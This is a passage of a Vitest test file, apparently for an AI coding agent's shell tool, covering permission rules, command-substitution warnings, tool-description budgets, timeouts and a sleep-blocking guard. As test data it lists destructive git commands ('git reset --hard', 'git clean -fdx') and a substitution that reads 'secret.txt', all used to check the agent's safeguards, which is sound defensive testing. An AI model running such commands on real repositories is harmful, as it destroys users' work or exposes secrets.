        build('git add /tmp/file && git commit -m "msg"'),
      );

      expect(details.rootCommand).toBe('git');
      expect(details.permissionRules).toEqual(['Bash(git commit *)']);
    });

    it.each([
      'git <&- push origin',
      'git <&- show "(topic)[1]"',
      '  git <&- push origin  ',
    ])(
      'persists and reloads a full-command fallback for %s',
      async (command) => {
        const fallback = command.replace(/^[ \t]+|[ \t]+$/g, '');
        const details = (await build(command).getConfirmationDetails(
          new AbortController().signal,
        )) as ToolExecuteConfirmationDetails;
        const saved: string[] = [];
        const config = {
          getPermissionsAllow: () => saved,
          getPermissionsAsk: () => [],
          getPermissionsDeny: () => [],
          getProjectRoot: () => '/test/dir',
          getCwd: () => '/test/dir',
        };
        const pm = new PermissionManager(config);
        pm.initialize();
        const persist = vi.fn(
          async (_scope: string, _type: string, rule: string) => {
            saved.push(rule);
          },
        );
        injectPermissionRulesIfMissing(details, {
          toolName: 'run_shell_command',
          command,
        });
        await persistPermissionOutcome(
          ToolConfirmationOutcome.ProceedAlwaysProject,
          details,
          persist,
          pm,
        );

        expect(persist).toHaveBeenCalledExactlyOnceWith(
          'project',
          'allow',
          `Bash(${fallback})`,
        );
        expect(details.permissionRules).toEqual([`Bash(${fallback})`]);
        expect(saved).toEqual([`Bash(${fallback})`]);
        expect(await pm.isCommandAllowed(command)).toBe('allow');
        const reloaded = new PermissionManager(config);
        reloaded.initialize();
        expect(await reloaded.isCommandAllowed(command)).toBe('allow');
        expect(await reloaded.isCommandAllowed('git reset --hard')).not.toBe(
          'allow',
        );
        expect(await reloaded.isCommandAllowed('git clean -fdx')).not.toBe(
          'allow',
        );
        expect(mockShellExecutionService).not.toHaveBeenCalled();
      },
    );

    it.each([
      'for f in *; do echo $f; done',
      'git > *.log push origin main',
      'git 3>/tmp/protected push origin main',
      'git <> /tmp/gate status',
    ])(
      'does not offer a persistent rule when a safe rule is unavailable: %s',
      async (command) => {
        const details = await detailsOf(build(command));
        expect(details.permissionRules).toEqual([]);
        expect(details.hideAlwaysAllow).toBeUndefined();
      },
    );

    it.each(['&>', '&>>'])(
      'keeps the push scope when both output streams are redirected with %s',
      async (operator) => {
        const command = `git ${operator} /tmp/log push origin main`;
        const details = await detailsOf(build(command));
        expect(details.permissionRules).toEqual([
          'Bash(git push *)',
          `Bash(${command})`,
        ]);
      },
    );

    it('keeps non-empty rules while adding a fallback for an unparsed sub-command', async () => {
      const details = await detailsOf(
        build('npm install && git <&- push origin'),
      );
      expect(details.permissionRules).toEqual([
        'Bash(npm install)',
        'Bash(git <&- push origin)',
      ]);
    });

    it('should pass the invocation directory to permission-manager command checks', async () => {
      const pm = {
        isCommandAllowed: vi.fn().mockResolvedValue('ask'),
      } as unknown as PermissionManager;
      (mockConfig.getPermissionManager as Mock).mockReturnValue(pm);

      await detailsOf(
        build('git commit -m "msg"', { directory: '/test/dir/subdir' }),
      );

      expect(pm.isCommandAllowed).toHaveBeenCalledWith(
        'git commit -m "msg"',
        '/test/dir/subdir',
      );
    });

    it('should throw an error if validation fails', async () => {
      expect(() => build('')).toThrow();
    });

    // Issue #4093: command substitution must be visibly flagged in the
    // confirmation prompt rather than silently denied (see
    // ShellToolInvocation.getConfirmationDetails).
    describe('command substitution warning (issue #4093)', () => {
      /** The warnings for `command`, asserting the first flags substitution. */
      const expectSubstitutionWarning = async (command: string) => {
        const { warnings } = await detailsOf(build(command));
        expect(warnings?.[0]).toMatch(/command substitution/i);
        return warnings;
      };

      it('surfaces a warning for $() command substitution', async () => {
        const warnings = await expectSubstitutionWarning(
          'python3 -c "print($(echo hello))"',
        );

        expect(warnings).toBeDefined();
        expect(warnings).toHaveLength(1);
      });

      it.each([
        [
          'surfaces a warning for backtick command substitution',
          'echo `whoami`',
        ],
        [
          'surfaces a warning for <() process substitution',
          'diff <(ls /a) <(ls /b)',
        ],
        [
          'surfaces a warning for >() output process substitution',
          'echo data > >(tee log.txt)',
        ],
      ])('%s', async (_title, command) => {
        await expectSubstitutionWarning(command);
      });

      it('does not set warnings on commands without substitution', async () => {
        const details = await detailsOf(build('npm install'));

        // `warnings` should be omitted entirely when there's nothing to flag.
        expect(details.warnings).toBeUndefined();
      });

      // PR #4386 R4 (cid 3293075622): `buildShellExecWarnings`'s
      // `|| detectCommandSubstitution(rawCommand)` branch only fires when the
      // stripped inner command (`echo ok`) is clean but the env-prefix is not;
      // without this case, removing the `||` clause regresses nothing.
      it('surfaces a warning for substitution in the env-prefix of a shell wrapper', async () => {
        const warnings = await expectSubstitutionWarning(
          `FOO=$(cat secret.txt) bash -c 'echo ok'`,
        );

        expect(warnings).toBeDefined();
      });
    });
  });

  describe('getDescription', () => {
    const originalEnv = { ...process.env };

    afterEach(() => {
      process.env = { ...originalEnv };
    });

    function buildForShape(
      platform: 'linux' | 'win32',
      comSpec?: string,
      msystem?: string,
    ): ShellTool {
      vi.mocked(os.platform).mockReturnValue(platform);
      delete process.env['ComSpec'];
      delete process.env['MSYSTEM'];
      delete process.env['TERM'];
      if (comSpec) process.env['ComSpec'] = comSpec;
      if (msystem) process.env['MSYSTEM'] = msystem;
      return new ShellTool(mockConfig);
    }

    const CMD = 'C:\\WINDOWS\\System32\\cmd.exe';
    const WIN_PS =
      'C:\\WINDOWS\\System32\\WindowsPowerShell\\v1.0\\powershell.exe';
    const PWSH = 'C:\\Program Files\\PowerShell\\7\\pwsh.exe';

    it('should return the windows description when on windows', async () => {
      const shellTool = buildForShape('win32');
      expect(shellTool.description).toMatchSnapshot();
      expectText(shellTool.description, [
        "Use '&' only when you need to run commands sequentially",
        "DO NOT use ';' or newlines to separate commands in cmd.exe.",
      ]);
      expect(getCommandParameterDescription(shellTool)).toBe(
        'Exact cmd.exe command to execute as `cmd.exe /d /s /c <command>`',
      );
    });

    it.each(['cmd.exe', 'powershell.exe'])(
      'advertises Bash for SSH when the local shell is %s',
      async (localShell) => {
        const local = buildForShape('win32', localShell);
        expect(getCommandParameterDescription(local)).not.toContain('bash -c');
        const remote = new SshExecutionEnvironment(
          { host: 'test-host', directory: '/remote' },
          'C:\\ssh-anchor',
        );
        onTestFinished(() => remote.dispose());
        mockConfig.getExecutionEnvironment = vi.fn().mockReturnValue(remote);
        const tool = new ShellTool(mockConfig);
        expectText(
          tool.description,
          ['The active shell is Bash.'],
          ['The active shell is PowerShell.', 'cmd.exe'],
        );
        expect(tool.schema.description).toContain('`bash -c <command>`');
        expect(getCommandParameterDescription(tool)).toBe(
          'Exact bash command to execute as `bash -c <command>`',
        );
      },
    );

    it('should return the non-windows description when not on windows', async () => {
      vi.mocked(os.platform).mockReturnValue('linux');
      const shellTool = new ShellTool(mockConfig);
      expect(shellTool.description).toMatchSnapshot();
      expect(getCommandParameterDescription(shellTool)).toBe(
        'Exact bash command to execute as `bash -c <command>`',
      );
    });

    it('should describe PowerShell when ComSpec points to powershell.exe', async () => {
      const shellTool = buildForShape('win32', WIN_PS);

      expectText(
        shellTool.description,
        [
          '`powershell.exe -NoProfile -Command <command>`',
          'The active shell is PowerShell.',
          'Do NOT use Bash-only forms such as ANSI-C quoting',
          "Windows PowerShell does not support '&&'.",
        ],
        ["use a single run_shell_command call with '&&'"],
      );
      expect(getCommandParameterDescription(shellTool)).toBe(
        'Exact PowerShell command to execute as `powershell.exe -NoProfile -Command <command>`',
      );
    });

    it('should describe pwsh when ComSpec points to pwsh.exe', async () => {
      const shellTool = buildForShape('win32', PWSH);

      expectText(shellTool.description, [
        '`pwsh.exe -NoProfile -Command <command>`',
        "use a single run_shell_command call with '&&'",
      ]);
      expect(getCommandParameterDescription(shellTool)).toBe(
        'Exact PowerShell command to execute as `pwsh.exe -NoProfile -Command <command>`',
      );
    });

    it('should describe bash when Windows is running in Git Bash', async () => {
      const shellTool = buildForShape('win32', CMD, 'MINGW64');

      expectText(
        shellTool.description,
        ['`bash -c <command>`', 'The active shell is Bash.', 'ANSI-C quoting'],
        ['Command process group can be terminated'],
      );
      expect(getCommandParameterDescription(shellTool)).toBe(
        'Exact bash command to execute as `bash -c <command>`',
      );
    });

    /**
     * Per-turn size budgets, as for Workflow and Agent (`workflow.test.ts`,
     * `agent-description-budget.test.ts`, #12054); this is the second-largest
     * resident description. Snapshots pin what it says, not how much
     * (`vitest -u` accepts any growth), and every character goes out on every
     * request. Budgets also keep shells comparable: cmd and PowerShell are
     * cheaper than bash, and levelling them up should be deliberate.
     * Measured: bash/linux 4,946 · Git Bash 4,771 · powershell.exe 4,456 ·
     * pwsh.exe 4,350 · cmd.exe 4,207; each budget adds ~350 (a sentence), so
     * a paragraph added to the shared prompt reddens all five rows.
     */
    const SHAPES: Array<
      [
        string,
        'linux' | 'win32',
        string | undefined,
        string | undefined,
        number,
      ]
    > = [
      ['bash on linux', 'linux', undefined, undefined, 4_670],
      ['Git Bash on win32', 'win32', CMD, 'MINGW64', 4_490],
      ['powershell.exe', 'win32', WIN_PS, undefined, 4_390],
      ['pwsh.exe', 'win32', PWSH, undefined, 4_290],
      ['cmd.exe', 'win32', CMD, undefined, 4_150],
    ];

    it.each(SHAPES)(
      'keeps the %s description within its per-turn budget',
      (_name, platform, comSpec, msystem, budget) => {
        expect(
          buildForShape(platform, comSpec, msystem).description.length,
        ).toBeLessThanOrEqual(budget);
      },
    );

    // The other half of a budget: what may not be traded to meet one. #12054
    // lists these quoting, dedicated-tool and execution-boundary rules as
    // verbose-reading but load-bearing.
    it.each(SHAPES)(
      'keeps the call-boundary rules in the %s description',
      (_name, platform, comSpec, msystem) => {
        const { description } = buildForShape(platform, comSpec, msystem);
        for (const clause of [
          'DO NOT use it for file operations',
          'Content search: Use grep_search',
          'Read files: Use read_file',
          'up to 600000ms',
          'Shell argument quoting and special characters',
          'When issuing multiple commands',
          'use `task_stop` when a task id is available',
          'pkill node',
          'avoiding usage of `cd`',
        ]) {
          expect(description).toContain(clause);
        }
      },
    );

    // Other parameter descriptions don't vary by shell, so one shape suffices;
    // `command` does vary and is pinned exactly per shape above.
    it.each<[string, number]>([
      ['is_background', 350],
      ['directory', 250],
      ['description', 220],
      ['timeout', 100],
    ])(
      'keeps the %s parameter description within its budget',
      (name, budget) => {
        const schema = buildForShape('linux').schema.parametersJsonSchema as {
          properties: Record<string, { description?: string }>;
        };
        // No `?? 0` fallback: renaming one of these parameters must fail the
        // row rather than pass it on a length of zero.
        const description = schema.properties[name]?.description;
        if (description === undefined) {
          throw new Error(`shell schema has no budgeted parameter "${name}"`);
        }
        expect(description.length).toBeLessThanOrEqual(budget);
      },
    );
  });

  describe('timeout parameter', () => {
    const TIMED_OUT =
      'Command timed out after 5000ms before it could complete.';

    /** Runs a 5s-timeout foreground command under `signal`, then settles it with `result`. */
    const runTimed = (
      result: Partial<ShellExecutionResult>,
      { signal = new AbortController().signal, beforeSettle = () => {} } = {},
    ) => {
      const promise = build('long-running-command', { timeout: 5000 }).execute(
        signal,
      );
      beforeSettle();
      resolveExecutionPromise(
        shellResult({ exitCode: null, aborted: true, ...result }),
      );
      return promise;
    };

    it('should validate timeout parameter correctly', async () => {
      for (const [timeout, error] of [
        [5000, null], // Valid timeout
        [500, null], // Valid small timeout
        [0, 'params/timeout must be >= 1'], // Zero timeout
        [-1000, 'params/timeout must be >= 1'], // Negative timeout
        [700000, 'params/timeout must be <= 600000'], // Timeout too large
        [5000.5, 'params/timeout must be integer'], // Non-integer timeout
        // Non-number timeout (schema validation catches this first)
        ['invalid' as unknown as number, 'params/timeout must be integer'],
      ] as Array<[number, string | null]>) {
        const act = () => build('echo test', { timeout });
        if (error === null) expect(act).not.toThrow();
        else expect(act).toThrow(error);
      }
    });

    it('should include timeout in description for foreground commands', async () => {
      const invocation = build('npm test', { timeout: 30000 });

      expect(invocation.getDescription()).toBe('npm test [timeout: 30000ms]');
    });

    it('should not include timeout in description for background commands', async () => {
      const invocation = build('npm start', {
        is_background: true,
        timeout: 30000,
      });

      expect(invocation.getDescription()).toBe('npm start [background]');
    });

    it('should create combined signal with timeout for foreground execution', async () => {
      const mockAbortSignal = new AbortController().signal;
      const promise = build('sleep 1', { timeout: 5000 }).execute(
        mockAbortSignal,
      );
      resolveExecutionPromise(shellResult());
      await promise;

      // Verify that ShellExecutionService was called with a combined signal
      expectSpawned(expect.any(String));

      // The signal passed should be different from the original signal
      const calledSignal = mockShellExecutionService.mock.calls[0][3];
      expect(calledSignal).not.toBe(mockAbortSignal);
    });

    it('keeps the first timeout after a later user cancellation', async () => {
      const userAbortController = new AbortController();
      stubAbortSignal(fakeSignal(false), timedOutSignal());

      const result = await runTimed(
        { output: 'partial output' },
        {
          signal: userAbortController.signal,
          beforeSettle: () => userAbortController.abort(),
        },
      );

      expectText(result.llmContent, [
        'Command timed out after 5000ms',
        'Below is the output before it timed out',
      ]);
      expect(shellResultText(result.returnDisplay)).toContain(TIMED_OUT);
      expect(result.returnDisplay).toMatchObject({
        type: 'shell_result',
        output: 'partial output',
        outcome: 'timed_out',
        error: expect.stringContaining('timed out'),
      });
      expect(shellResultText(result.returnDisplay)).toContain('partial output');
      expect(result.error).toEqual({
        message: TIMED_OUT,
        type: ToolErrorType.EXECUTION_TIMEOUT,
      });
      // A timeout is reported as a tool error, never as a returned interruption.
      expect(result.interruptedBeforeCompletion).toBeUndefined();
    });

    it('returns a structured timeout when the command produced no output', async () => {
      stubAbortSignal(timedOutSignal());

      const result = await runTimed({});

      expect(result.llmContent).toContain(
        'There was no output before it timed out.',
      );
      expect(shellResultText(result.returnDisplay)).toContain(
        'There was no output before it timed out.',
      );
      expect(result.error?.type).toBe(ToolErrorType.EXECUTION_TIMEOUT);
    });

    it('keeps truncated timeout detail out of the operational error summary', async () => {
      await spyTruncation({
        content:
          'Tool output was too large and has been truncated.\n' +
          'Full output saved to: /tmp/tool-output.txt',
        outputFile: '/tmp/tool-output.txt',
      });
      stubAbortSignal(timedOutSignal());

      const result = await runTimed({ output: 'x'.repeat(40_000) });

      expect(result.llmContent).toContain('/tmp/tool-output.txt');
      expect(shellResultText(result.returnDisplay)).toContain(
        '/tmp/tool-output.txt',
      );
      expect(result.error).toEqual({
        message: TIMED_OUT,
        type: ToolErrorType.EXECUTION_TIMEOUT,
      });
    });

    it('keeps the first user cancellation after a later timeout', async () => {
      const userAbortController = new AbortController();
      stubAbortSignal(
        { aborted: true },
        fakeSignal(true, new DOMException('cancelled', 'AbortError')),
      );

      const result = await runTimed(
        {},
        {
          signal: userAbortController.signal,
          beforeSettle: () => userAbortController.abort(),
        },
      );
      expect(result.llmContent).toContain('cancelled by user');
      expect(result.error).toBeUndefined();
    });

    it('should use default timeout behavior when timeout is not specified', async () => {
      const promise = build('echo test').execute(new AbortController().signal);
      resolveExecutionPromise(shellResult({ output: 'test' }));
      await promise;

      // Should create a combined signal with the default timeout when no timeout is specified
      expectSpawned(expect.any(String));
    });
  });
});

describe('parseNumstat', () => {
  it('parses text-diff entries as (additions + deletions) * 40', () => {
    // Format: "<adds>\t<dels>\t<path>"
    const out = '2\t3\tsrc/main.ts';
    expect(parseNumstat(out).get('src/main.ts')).toBe(200);
  });

  it('uses a fixed fallback for binary entries (- - path)', () => {
    const out = ['-\t-\tassets/logo.png', '5\t0\tsrc/main.ts'].join('\n');
    const sizes = parseNumstat(out);
    // Binary file still lands in the map so attribution doesn't drop
    // it via diffSize=0; exact size doesn't matter, the constant just
    // needs to be > 0.
    expect(sizes.get('assets/logo.png')).toBeGreaterThan(0);
    expect(sizes.get('src/main.ts')).toBe(200);
  });

  it('normalizes brace rename notation to the new path', () => {
    const out = '3\t1\tsrc/{old => new}/file.ts';
    expect([...parseNumstat(out).keys()]).toEqual(['src/new/file.ts']);
  });

  it('normalizes bare cross-directory rename to the new path', () => {
    const out = '1\t1\told/dir/file.ts => new/dir/file.ts';
    expect([...parseNumstat(out).keys()]).toEqual(['new/dir/file.ts']);
  });

  it('ignores malformed lines instead of crashing', () => {
    const out = [
      '',
      'garbage line',
      '5\t2\tsrc/ok.ts',
      'a\tb\tsrc/bad.ts',
    ].join('\n');
    const sizes = parseNumstat(out);
    expect([...sizes.keys()]).toEqual(['src/ok.ts']);
  });
});

describe('detectBlockedSleepPattern', () => {
  const STANDALONE_5 = 'standalone sleep 5';
  const THEN_ECHO_OK = 'sleep 5 followed by: echo ok';
  it.each<[string, Array<[command: string, expected: string | null]>]>([
    [
      'blocks standalone sleep >= 2s',
      [
        ['sleep 5', STANDALONE_5],
        ['sleep 10', 'standalone sleep 10'],
        ['sleep 2.5', 'standalone sleep 2.5'],
        ['sleep 2s', 'standalone sleep 2s'],
        ['sleep 2000ms', 'standalone sleep 2000ms'],
        ['sleep 3m', 'standalone sleep 3m'],
      ],
    ],
    [
      'blocks sleep followed by another command',
      [
        [
          'sleep 5 && curl http://localhost',
          'sleep 5 followed by: curl http://localhost',
        ],
        ['sleep 3; echo done', 'sleep 3 followed by: echo done'],
        ['sleep 2.5 || echo done', 'sleep 2.5 followed by: echo done'],
        ['sleep 2s\necho done', 'sleep 2s followed by: echo done'],
      ],
    ],
    [
      'allows sleep < 2s',
      [
        ['sleep 1', null],
        ['sleep 0', null],
      ],
    ],
    [
      'allows sleep durations below 2 seconds',
      [
        ['sleep 0.5', null],
        ['sleep 1.5', null],
        ['sleep 1500ms', null],
      ],
    ],
    ['allows sleep not as first subcommand', [['echo hello && sleep 5', null]]],
    [
      'allows non-sleep commands',
      [
        ['cat file.txt', null],
        ['npm run dev', null],
      ],
    ],
    [
      'allows sleep in pipelines',
      [
        ['sleep 5 | cat', null],
        ['sleep 10 | while read line; do echo $line; done', null],
      ],
    ],
    [
      'allows backgrounded sleep (bare &)',
      [
        ['sleep 5 & echo done', null],
        ['sleep 10 & wait', null],
      ],
    ],
    ['returns null for empty command', [['', null]]],
    // Shell ignores trailing comments, so these are equivalent to
    // standalone foreground sleeps unless they use the explicit
    // intentional-sleep escape hatch.
    [
      'blocks sleep followed by a top-level shell comment',
      [
        ['sleep 5 # wait', STANDALONE_5],
        ['sleep 5  #wait', STANDALONE_5],
        ['sleep 2s   # comment', 'standalone sleep 2s'],
        ['sleep 5 && echo ok # trailing', THEN_ECHO_OK],
      ],
    ],
    [
      'allows standalone sleep with an intentional sleep comment',
      [
        ['sleep 5 # intentional-sleep: wait for MCP rate limit reset', null],
        ['sleep 2s # intentional-sleep: deliberate rate limit backoff', null],
        ['sleep 10m # intentional-sleep: wait for MCP rate limit reset', null],
      ],
    ],
    [
      'requires a meaningful intentional sleep reason',
      [
        ['sleep 5 # intentional-sleep:', STANDALONE_5],
        ['sleep 5 # intentional-sleep: wait', STANDALONE_5],
        ['sleep 5 # intentional-sleep: 1234567', STANDALONE_5],
        ['sleep 5 # intentional-sleep: 12345678', null],
      ],
    ],
    [
      'blocks intentional sleep comments above the duration cap',
      [
        [
          'sleep 601s # intentional-sleep: wait for MCP rate limit reset',
          'standalone sleep 601s',
        ],
      ],
    ],
    [
      'does not allow intentional sleep comments on leading sleep chains',
      [
        [
          'sleep 5 && echo ok # intentional-sleep: wait for rate limit reset',
          THEN_ECHO_OK,
        ],
      ],
    ],
    [
      'does not allow intentional sleep comments to hide newline commands',
      [
        [
          'sleep 5 # intentional-sleep: wait for rate limit reset\necho ok',
          THEN_ECHO_OK,
        ],
      ],
    ],
    [
      'preserves commands after a shell comment newline',
      [['sleep 5 # wait\necho ok', THEN_ECHO_OK]],
    ],
    // `#` inside single quotes is literal, so the suffix is not a comment
    // and the existing separator logic still rejects it.
    [
      'does not treat in-quoted `#` as a comment',
      [["sleep 5 'arg # not a comment'", null]],
    ],
    // This mirrors the shell validator call site: the foreground sleep
    // guard runs on `stripShellWrapper(params.command)`, so `bash -c` and
    // sibling wrappers cannot route around the block by hiding the sleep
    // inside a `-c` script. A wrapped sleep < 2s is still allowed.
    [
      'blocks wrapped foreground sleep when paired with stripShellWrapper',
      [
        [stripShellWrapper("bash -c 'sleep 5'"), STANDALONE_5],
        [stripShellWrapper("sh -c 'sleep 10'"), 'standalone sleep 10'],
        [stripShellWrapper("zsh -c 'sleep 2s'"), 'standalone sleep 2s'],
        [
          stripShellWrapper("bash -c 'sleep 5 && curl http://localhost'"),
          'sleep 5 followed by: curl http://localhost',
        ],
        [stripShellWrapper("bash -c 'sleep 1'"), null],
      ],
    ],
  ])('%s', (_title, cases) => {
    for (const [command, expected] of cases) {
      expect(detectBlockedSleepPattern(command)).toBe(expected);
    }
  });
});
